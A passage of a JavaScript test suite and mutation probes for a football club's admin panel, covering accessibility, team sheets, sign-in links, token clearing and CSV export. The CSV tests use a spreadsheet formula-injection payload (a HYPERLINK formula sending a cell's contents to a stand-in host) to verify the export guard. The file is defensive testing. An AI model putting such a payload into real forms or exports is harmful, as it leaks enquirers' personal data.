       "nothing yet" there would send somebody looking for traffic when what is
       missing is a file nobody has executed. */
    const onlyDaily = (method, q) => (/page_stats_hourly\?|page_routes\?|page_tags\?|page_events\?|page_places\?|page_trails\?/.test(q) || DETAIL_RE.test(q)
      ? Promise.reject(new Error('404')) : statRows);
    const halfCtx = await PR.boot({ rows: { rest: onlyDaily } });
    const half = (await PR.openPanel(halfCtx, 'stats')).body.textContent.replace(/\s+/g, ' ');
    check('with 007 run and 009 not the screen names the migration that adds the hour and route',
      /009_page_routes\.sql/.test(half) && /24 page views/.test(half)
        && /The route through the site\s*Not switched on yet/.test(half)
        && /010_page_events\.sql/.test(half)
        && /011_page_places_trails\.sql/.test(half)
        && /012_page_detail_and_consented\.sql/.test(half),
      half.slice(0, 200));
  }

  /* ---------------------------------------------------------------------
     A CSV THE CLUB EXPORTS IS A FILE A STRANGER HALF WROTE.

     The Inbox's name, subject, message and phone columns come off the public
     contact form through the anonymous insert the forms depend on, and the
     same helper writes the supporter list and the sponsorship pipeline. Excel
     and Google Sheets evaluate a cell that OPENS with =, +, - or @, so a
     formula typed into a name field runs on the club's machine against a file
     holding every other enquirer's name, email and telephone number.

     ASKED OF THE SHIPPED HELPER, not of the source, and asked with a payload
     that is also valid CSV - the quoting was always correct and was never the
     defence, so a check that only parsed the row back would have passed
     throughout. */
  {
    const ctx = await PR.boot({ rows });
    const csv = ctx.win.CPU && ctx.win.CPU.csv;
    check('the panel ships the shared CSV helper', typeof csv === 'function');
    if (typeof csv === 'function') {
      const payload = '=HYPERLINK("https://x/?q="&C2,"your enquiry")';
      const line = csv([{ name: payload, email: 'a@b.co' }], ['name', 'email']).split('\n')[1];
      /* The cell must not START a formula. Quoted or not, the spreadsheet
         reads what the parser hands back. */
      check('a formula in an enquiry name cannot open a cell in the exported CSV',
        !/^"?=/.test(line) && line.indexOf("'=HYPERLINK") > -1, line.slice(0, 90));
      /* And it is still the same text, so the club can read its own lead. */
      check('and the name is still legible in the export',
        line.indexOf('your enquiry') > -1 && line.indexOf('a@b.co') > -1, line.slice(0, 90));
      /* Every character a spreadsheet treats as a formula opener, not just =. */
      check('+, - and @ are neutralised as well as =',
        ['+1', '-1', '@x'].every((v) => csv([{ a: v }], ['a']).split('\n')[1].charAt(0) === "'"),
        ['+1', '-1', '@x'].map((v) => csv([{ a: v }], ['a']).split('\n')[1]).join(' | '));
      /* The negative: an ordinary cell is NOT given an apostrophe, or every
         export would be littered with them and the check above would pass on
         a helper that quoted everything blindly. */
      check('an ordinary cell is left exactly as it was',
        csv([{ a: 'Andrew Allen' }], ['a']).split('\n')[1] === 'Andrew Allen',
        csv([{ a: 'Andrew Allen' }], ['a']));
    }
  }

  return out;
}

/* ==========================================================================
   MUTATION PROBES

   Each one breaks the mechanism a check above guards and asserts the check
   goes red. A check that has never been seen to fail is a check nobody has
   tested, and this panel has shipped three of those.
   ========================================================================== */
export async function panelProbes() {
  const out = [];
  const rows = fixtureRows();
  const probe = (name, fn) => out.push({ name, fn });

  const results = [];

  /* PROBE 1: break the hint wiring the way it was actually broken - by
     looking for the wrong class - and confirm the hint check notices. */
  {
    const ctx = PR.boot({
      rows,
      /* The shipped file is minified, so the probe targets the literal the
         wiring actually reads. Replacing something that is not there would
         make this probe a no-op - which is how a probe lies. */
      transform: (src, file) => (file === 'control.js'
        ? bust(src, '"field__hint"', '"zz-no-such-class"')
        : src),
    });
    const r = await PR.openPanel(ctx, 'fixtures');
    let hints = 0; let wired = 0;
    for (const el of r.body.querySelectorAll('input,select,textarea')) {
      const scope = el.closest('label') || el;
      const next = scope.nextElementSibling;
      const own = next && next.classList
        && (next.classList.contains('field__hint') || next.classList.contains('cp-note')) ? next : null;
      if (own) { hints += 1; if (own.id && el.getAttribute('aria-describedby') === own.id) wired += 1; }
    }
    results.push({
      name: 'probe: breaking the hint wiring turns the hint check red',
      cond: hints > 0 && wired < hints,
      detail: `${wired} of ${hints}`,
    });
  }

  /* PROBE 2: hand every player dropdown the whole club and confirm the team
     sheet check notices. */
  {
    const ctx = PR.boot({
      rows,
      /* The real failure was never in offer() itself: it was that the thing
         offer() narrows BY resolved to nothing, so every picker fell through
         to the club ring. Emptying the sheet reproduces exactly that.
         Note what does NOT work here - swapping the scope string, because
         the call sites carry the same literal and change with it. */
      transform: (src, file) => (file.includes('matchedit')
        ? bust(src, /\.onSheet=\w+\.starters\.concat\(\w+\.bench\)/, '.onSheet=[]')
        : src),
    });
    let red = false;
    try {
      const res = await PR.openPanel(ctx, 'results');
      for (const tr of res.body.querySelectorAll('tr[data-key]')) {
        const m = rows.matches.find((x) => x.key === tr.getAttribute('data-key'));
        if (!m || (m.data.starters || []).length < 11) continue;
        const size = new Set([...(m.data.starters || []), ...(m.data.bench || [])].map((x) => String(x.num))).size;
        PR.click(tr.querySelector('[data-edit]'));
        await PR.settle(ctx);
        const modal = ctx.doc.querySelector('.modal-backdrop');
        if (!modal) { red = true; break; }
        /* The own-goal choice on a scorer dropdown is not a player and is not a
       claim about anybody on the sheet, so it is not counted against the
       ring. Everything else with a value is a person. */
    const opts = (s) => s.querySelectorAll('option')
      .filter((o) => o.getAttribute('value') && o.getAttribute('value') !== 'og').length;
        const capt = modal.querySelector('#m-capt');
        red = !capt || opts(capt) !== size;
        break;
      }
    } catch (e) { red = true; }
    results.push({
      name: 'probe: widening the player dropdowns turns the team-sheet check red',
      cond: red,
    });
  }

  /* PROBE 3: empty the body instead of replacing it, and confirm the
     stacked-listener check notices.

     Counted as LISTENERS on the panel body, not as writes. Writes were the
     first attempt and they were the wrong instrument: the add button
     validates before it saves, so one click wrote nothing whether the
     listeners had stacked or not, and the probe reported the check weak when
     the check was simply asking the wrong question. */
  {
    const measure = async (transform) => {
      const ctx = PR.boot({ rows, transform });
      await PR.openPanel(ctx, 'fixtures');
      await PR.openPanel(ctx, 'fixtures');
      await PR.openPanel(ctx, 'fixtures');
      const body = ctx.doc.querySelector('#panel-fixtures [data-panel-body]');
      let n = 0;
      body._listeners.forEach((a) => { n += a.length; });
      return n;
    };
    const good = await measure(undefined);
    const bad = await measure((src, file) => (file === 'control.js'
      /* AIMED AT THE SHAPE, not at names the minifier owns. This was pinned to
         `var r=a.cloneNode(!1);a.parentNode.replaceChild(r,a)` and an edit to
         an unrelated part of 10-app.js renamed both bindings, so bust() threw.
         That is the probe working - it refuses to be a no-op - but a pattern
         that survives a rename is better than one re-aimed every time
         something moves. */
      ? bust(src, /var (\w+)=(\w+)\.cloneNode\(!1\);\2\.parentNode\.replaceChild\(\1,\2\)/,
        'var $1=$2;$1.innerHTML=""')
      : src));
    results.push({
      name: 'probe: emptying the panel body instead of replacing it stacks its listeners',
      cond: bad > good && good <= 2,
      detail: `replaced: ${good} listeners after three renders; emptied: ${bad}`,
    });
  }

  /* PROBE 4: the title must come from the nav LABEL, because the button
     also holds a count badge that setCount fills and then HIDES - and hidden
     text is still textContent. That is how the Fixtures screen came to be
     headed "Fixtures 0". The probe puts a hidden badge on the button, the
     way setCount does, and reads the title back both ways. */
  {
    const readTitle = async (transform) => {
      const ctx = PR.boot({ rows, transform });
      const btn = ctx.doc.querySelector('[data-module="fixtures"]');
      const badge = ctx.doc.createElement('span');
      badge.className = 'cp-nav__count';
      badge.textContent = '0';
      badge.hidden = true;
      btn.appendChild(badge);
      await PR.openPanel(ctx, 'fixtures');
      return ctx.doc.querySelector('[data-cp-title]').textContent.trim();
    };
    const good = await readTitle(undefined);
    const bad = await readTitle((src, file) => (file === 'control.js'
      /* The minified binding name is not part of what this probe is testing,
         and pinning it made an unrelated nav entry re-aim the probe. Match
         whatever the minifier called it and put it back unchanged. */
      ? bust(src, /\[data-module="'\+(\w+)\+'"\] \.cp-nav__label/, '[data-module="\'+$1+\'"]')
      : src));
    results.push({
      name: 'probe: titling a screen from the whole nav button brings the hidden count back',
      cond: good === 'Fixtures' && bad !== good && /0/.test(bad),
      detail: `label: "${good}"; whole button: "${bad}"`,
    });
  }

  /* PROBE 5: take the labels away and confirm the accessible-name check
     notices. Without this, "every control has a name" is a sentence that has
     never been tested against a control that has not. */
  {
    const ctx = PR.boot({
      rows,
      transform: (src, file) => (file.includes('control-match.js') || file === 'control.js'
        ? src.split('<label').join('<span').split('</label>').join('</span>')
        : src),
    });
    const r = await PR.openPanel(ctx, 'fixtures');
    const doc = ctx.doc;
    const namedNow = (el) => {
      if ((el.getAttribute('aria-label') || '').trim()) return true;
      const id = el.getAttribute('id');
      if (id && doc.querySelector('label[for="' + id + '"]')) return true;
      const w = el.closest('label');
      return !!(w && w.textContent.trim());
    };
    const unnamed = r.body.querySelectorAll('input,select,textarea').filter((e) => !namedNow(e));
    results.push({
      name: 'probe: stripping the labels turns the accessible-name check red',
      cond: unnamed.length > 0,
      detail: `${unnamed.length} controls left unnamed`,
    });
  }


  /* PROBE 6: cut the cover out of the save and confirm the record notices.
     Aimed at the minified call itself rather than at the chunk name, because
     a save that fetched the chunk and then drew nothing is exactly the shape
     this check exists to catch. */
  {
    const ctx = PR.boot({
      rows,
      canvas: true,
      transform: (src, file) => (file === 'control-matchedit.js'
        ? bust(src, 'CPCOVERS.ensure("matches"', 'CPCOVERS.nothing&&0&&window.CPCOVERS.ensure("matches"')
        : src),
    });
    const res = await PR.openPanel(ctx, 'results');
    let drewAnything = true;
    for (const tr of res.body.querySelectorAll('tr[data-key]')) {
      const m = rows.matches.find((x) => x.key === tr.getAttribute('data-key'));
      if (m && !(m.data || {}).cover && (m.data.starters || []).length >= 11) {
        PR.click(tr.querySelector('[data-edit]'));
        await PR.settle(ctx);
        PR.flushMutations(ctx.doc.body);
        await PR.settle(ctx);
        const modal = ctx.doc.querySelector('.modal-backdrop');
        ctx.store.writes.length = 0;
        PR.click(modal.querySelector('[data-save]'));
        await PR.settle(ctx);
        await PR.settle(ctx);
        drewAnything = ctx.store.writes.some((w) => w.op === 'upsert' && (w.d || {}).cover);
        break;
      }
    }
    results.push({
      name: 'probe: cutting the cover out of the save turns the cover check red',
      cond: drewAnything === false,
      detail: 'a cover was still written with the drawing call removed',
    });
  }


  /* PROBE 7: let the sign-in link create the account it emails, which is the
     one thing that turns a convenience into a way of minting Supabase users
     from behind a club word anybody can read in a shipped file. Aimed at the
     minified literal, because `false` is `!1` by the time it ships. */
  {
    const sent = [];
    const ctx = PR.boot({
      rows,
      fetch: (u, o2) => {
        sent.push({ url: String(u), body: o2 && o2.body });
        return Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({}) });
      },
      transform: (src, file) => (file === 'control.js'
        ? bust(src, 'create_user:!1', 'create_user:!0')
        : src),
    });
    await ctx.win.CP.sendLink('somebody@example.com', 'https://www.suesangelsfc.co.uk/control.html');
    const otp = sent.filter((r) => r.url.indexOf('/auth/v1/otp') > -1)[0];
    let body = {};
    try { body = JSON.parse((otp || {}).body || '{}'); } catch (e) { body = {}; }
    results.push({
      name: 'probe: letting the link create accounts turns the sign-in check red',
      cond: !!otp && body.create_user !== false,
      detail: otp ? otp.body : 'nothing was sent, so the probe proved nothing',
    });
  }

  /* PROBE 8: leave the tokens in the address bar and confirm the check that
     they are cleared notices. The fragment is the panel's own router, so
     this is not tidiness: it is a panel called `access_token=ey...`. */
  {
    const ctx = PR.boot({
      rows,
      fetch: (u) => (String(u).indexOf('/auth/v1/user') > -1
        ? Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({ id: 'u-1', email: 'c@e.com' }) })
        : Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({}) })),
      transform: (src, file) => (file === 'control.js'
        ? bust(src, 'history.replaceState(null,', 'history.nothing&&history.replaceState(null,')
        : src),
    });
    ctx.win.location.hash = '#access_token=A1&refresh_token=R1&expires_in=3600';
    const got = await ctx.win.CP.fromLink();
    results.push({
      name: 'probe: leaving the tokens in the address bar turns the routing check red',
      cond: !!got && String(ctx.win.location.hash).indexOf('access_token') > -1,
      detail: `hash ${JSON.stringify(ctx.win.location.hash)}`,
    });
  }

  /* PLAYED AND NOT RECORDED. `baselineFixtures` offers to IMPORT a transcribed
     fixture and is filtered to what the site still calls upcoming, so the
     Brockwell match of 8 November stopped being offered at the same moment it
     stopped being a fixture: no Enter result anywhere in the panel, and the
     only route left was typing the date, the opponent, the competition and the
     venue into Results by hand.

     CRAFTED, never read off the shipped seed. A check over today's data would
     be green while a fixture happens to be overdue and vacuous the week
     everything is recorded, which is how a mechanism ends up with no test by
     the time somebody needs it. Both halves are asked: a dated fixture with no
     record is offered, and an UNDATED one is not, because a cup tie with no
     day on it cannot be overdue and must wait rather than nag. */
  {
    const due = [
      { id: 'f20200101-probe', iso: '2020-01-01', date: '1 Jan 2020',
        home: 'Probe Rovers', away: "Sue's Angels FC", competition: 'League Eight',
        venue: 'Probe Park', kick: '10:30', neutral: false },
      { id: 'f29991231-undated', iso: '', date: '',
        home: "Sue's Angels FC", away: 'Undated Athletic', competition: "President's Cup",
        venue: '', kick: '', neutral: false },
    ];
    const ctx = PR.boot({
      rows,
      transform: (src, file) => (file === 'control-seed.js'
        ? `${src};window.SA_SEED.awaitingResult=${JSON.stringify(due)};`
        : src),
    });
    const res = await PR.openPanel(ctx, 'results');
    const btns = Array.from(res.body.querySelectorAll('[data-due]'));
    const ids = btns.map((b) => b.getAttribute('data-due'));
    results.push({
      name: 'a fixture that has been played and never recorded is offered on the results screen',
      cond: ids.indexOf('f20200101-probe') > -1,
      detail: `offered ${JSON.stringify(ids)}`,
    });
    results.push({
      name: 'and a fixture with no date is not, because it cannot be overdue',
      cond: ids.indexOf('f29991231-undated') === -1,
      detail: `offered ${JSON.stringify(ids)}`,
    });

    /* And pressing it has to OPEN the editor on that fixture. A banner that
       counts the gap and does nothing about it is the duplication the button
       exists to remove. */
    let seeded = '';
    const btn = btns.filter((b) => b.getAttribute('data-due') === 'f20200101-probe')[0];
    if (btn) {
      PR.click(btn);
      await PR.settle(ctx);
      PR.flushMutations(ctx.doc.body);
      await PR.settle(ctx);
      const modal = ctx.doc.querySelector('.modal-backdrop');
      const opp = modal && modal.querySelector('#m-opp');
      seeded = opp ? String(opp.value || '') : '';
    }
    results.push({
      name: 'pressing it opens the match editor already carrying that fixture',
      cond: seeded === 'Probe Rovers',
      detail: `opponent read ${JSON.stringify(seeded)}`,
    });
  }

  /* PROBE: take the seeded list away and the three checks above go red. A
     banner reading its own hard-coded list would pass all of them. */
  {
    const ctx = PR.boot({
      rows,
      transform: (src, file) => (file === 'control-seed.js'
        ? `${src};window.SA_SEED.awaitingResult=[];`
        : src),
    });
    const res = await PR.openPanel(ctx, 'results');
    results.push({
      name: 'probe: an empty awaiting list turns the played-and-not-recorded check red',
      cond: res.body.querySelectorAll('[data-due]').length === 0,
      detail: 'a fixture was still offered with nothing seeded',
    });
  }

  /* PROBE: take the formula guard out of the shipped CSV helper and confirm
     the export check goes red.

     Aimed at the REGEX, which a minifier copies verbatim, rather than at the
     variable it tests - that name is the minifier's to choose, and a probe
     aimed at a renamed identifier finds nothing, throws, and asks to be
     re-aimed rather than silently passing. Neutered instead of deleted, so
     the helper still runs and the check is answering about the guard rather
     than about a file that would not parse. */
  {
    const ctx = await PR.boot({
      rows,
      transform: (src, file) => (file === 'control.js'
        ? bust(src, '/^[=+\\-@\\t\\r]/', '/^zzz-no-such-opener/')
        : src),
    });
    const csv = ctx.win.CPU && ctx.win.CPU.csv;
    const line = typeof csv === 'function'
      ? csv([{ a: '=HYPERLINK("https://x/?q="&C2,"your enquiry")' }], ['a']).split('\n')[1]
      : '';
    results.push({
      name: 'probe: removing the formula guard turns the CSV export check red',
      cond: typeof csv === 'function' && /^"?=/.test(line),
      detail: line.slice(0, 80) || 'CPU.csv was not reachable',
    });
  }

  /* PROBES: THE PLAYER THE SITE PUBLISHES AND THE PANEL CAN NOW ADOPT.

     Four, because the import has four separate ways to be quietly useless:
     no banner at all, a banner that never goes away, a banner that renames a
     real player, and an import that writes the roster and not the status -
     which is the one that reproduces the very bug the file exists downstream
     of, because a man in the roster with no status publishes as "Not at the
     club". Each probe is aimed at the SHIPPED chunk. */
  {
    const addOne = [{ num: 197, first: 'Crafted', last: 'Signing', position: 'Winger', season: '26/27', from: '2026-12-09' }];
    const seedAs = (list) => (src, file) => (file === 'control-seed.js'
      ? `${src};window.SA_SEED.playerAdditions=${JSON.stringify(list)};`
      : src);
    const both = (a, b) => (src, file) => b(a(src, file), file);
    const rosterWith = (players) => {
      const ph = (rows.player_photos || []).slice();
      const at = ph.findIndex((r) => r.key === 'roster:s2627');
      const was = at > -1 ? ((ph[at].data || {}).players || []) : [];
      const row = { key: 'roster:s2627', data: { ...(at > -1 ? ph[at].data : {}), players: [...was, ...players] } };
      if (at > -1) ph[at] = row; else ph.push(row);
      return { ...rows, player_photos: ph };
    };

    /* 1. No seeded list: the offer must not appear. A banner reading its own
          hard-coded list would pass every check above. */
    {
      const ctx = PR.boot({ rows, transform: seedAs([]) });
      const r = await PR.openPanel(ctx, 'squad');
      results.push({
        name: 'probe: with nothing seeded no player is offered for import',
        cond: !r.body.querySelector('[data-import-players]'),
        detail: 'an import was offered with an empty list',
      });
    }

    /* 2. Identity matched on the NUMBER instead of the name: a man the club
          has saved under a different shirt is then offered for ever, which
          is the fault the file's own retirement rule avoids.

          AIMED AT THE SHAPE, with every identifier captured, because `ident`
          and its parameter are names the minifier owns - and the obvious
          probe (swap `.first` for `.num` inside the identity itself) is a
          NO-OP here, which is worth recording: the rule strips everything
          that is not a letter, so "901 signing" and "197 signing" both
          reduce to "signing" and the offer goes away exactly as before. A
          probe that changes the shipped bytes and not the behaviour reports
          a check as weak when the check is fine. So this rekeys the map of
          who has already been saved, which is where the name is actually
          used as the key. */
    {
      const ctx = PR.boot({
        rows: rosterWith([{ num: 901, first: 'Crafted', last: 'Signing', position: 'Winger' }]),
        transform: both(seedAs(addOne), (src, file) => (file === 'control-squad.js'
          ? bust(src, /(\w+)\[(\w+)\((\w+)\)\]=1,(\w+)\[String\(\3\.num\)\]=\2\(\3\)/,
            '$1[String($3.num)]=1,$4[String($3.num)]=$2($3)')
          : src)),
      });
      const r = await PR.openPanel(ctx, 'squad');
      results.push({
        name: 'probe: matching a signing on his shirt number rather than his name keeps the offer up',
        cond: !!r.body.querySelector('[data-import-players]'),
        detail: 'the offer went away anyway, so the identity rule is not what hides it',
      });
    }

    /* 3. The number guard removed: the offer appears for a shirt that is now
          somebody else's, which an import would RENAME. */
    {
      const ctx = PR.boot({
        rows: rosterWith([{ num: 197, first: 'Somebody', last: 'Else', position: 'Defender' }]),
        transform: both(seedAs(addOne), (src, file) => (file === 'control-squad.js'
          ? bust(src, /&&\(!\w+\[String\(\w+\.num\)\]\|\|\w+\[String\(\w+\.num\)\]===\w+\)/, '')
          : src)),
      });
      const r = await PR.openPanel(ctx, 'squad');
      results.push({
        name: 'probe: removing the shirt-number guard offers a number that is somebody else\u2019s',
        cond: !!r.body.querySelector('[data-import-players]'),
        detail: 'still not offered, so the guard is not what withholds it',
      });
    }

    /* 4. The status write removed: the import then writes one record and the
          club's own screen reports the man it just saved as absent. */
    {
      const ctx = PR.boot({
        rows: rosterWith([]),
        transform: both(seedAs(addOne), (src, file) => (file === 'control-squad.js'
          ? bust(src, /"roster:status",\{status:(\w+)\}/, '"roster:zz-nowhere",{status:$1}')
          : src)),
      });
      const r = await PR.openPanel(ctx, 'squad');
      const btn = r.body.querySelector('[data-import-players]');
      if (btn) {
        ctx.store.writes.length = 0;
        btn.click();
        for (let i = 0; i < 120; i += 1) await Promise.resolve();
        await PR.settle(ctx);
      }
      const wrote = ctx.store.writes.filter((x) => x.op === 'upsert' && x.k === 'roster:status');
      results.push({
        name: 'probe: an import that writes no status row turns the status check red',
        cond: !!btn && wrote.length === 0,
        detail: btn ? `${wrote.length} status writes` : 'no import button to press',
      });
    }
  }

  return results;
}
